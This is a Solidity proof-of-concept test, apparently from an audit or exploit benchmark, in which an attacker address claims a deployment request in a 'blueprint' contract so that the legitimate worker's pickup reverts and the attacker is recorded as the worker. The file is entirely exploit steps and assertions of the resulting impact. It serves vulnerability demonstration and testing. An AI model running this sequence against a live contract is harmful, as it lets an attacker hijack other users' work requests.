// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L11_r1 is ExhibitHarness {
    address internal worker2 = address(0xB0B);
    address internal attacker = address(0xA11CE);
    address internal userB = address(0xC0FFEE);
    bytes32 internal pidA = bytes32(uint256(1));
    bytes32 internal pidB = bytes32(uint256(2));
    bytes32 internal reqA;
    bytes32 internal reqB;

    function exploit() internal override {
        _victim(worker2);
        _victim(userB);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        reqA = blueprint.createProjectIDAndDeploymentRequest(pidA, "proposalA", "url");
        reqB = blueprint.createProjectIDAndDeploymentRequest(pidB, "proposalB", "url");

        vm.prank(worker2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        blueprint.resetAgentCreationStatus(userB, 0);

        vm.prank(worker2);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB)
        );
        assertFalse(okAfter, "after probe should revert");

        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not Pickup");
        assertEq(worker, attacker, "worker not attacker");
    }
}
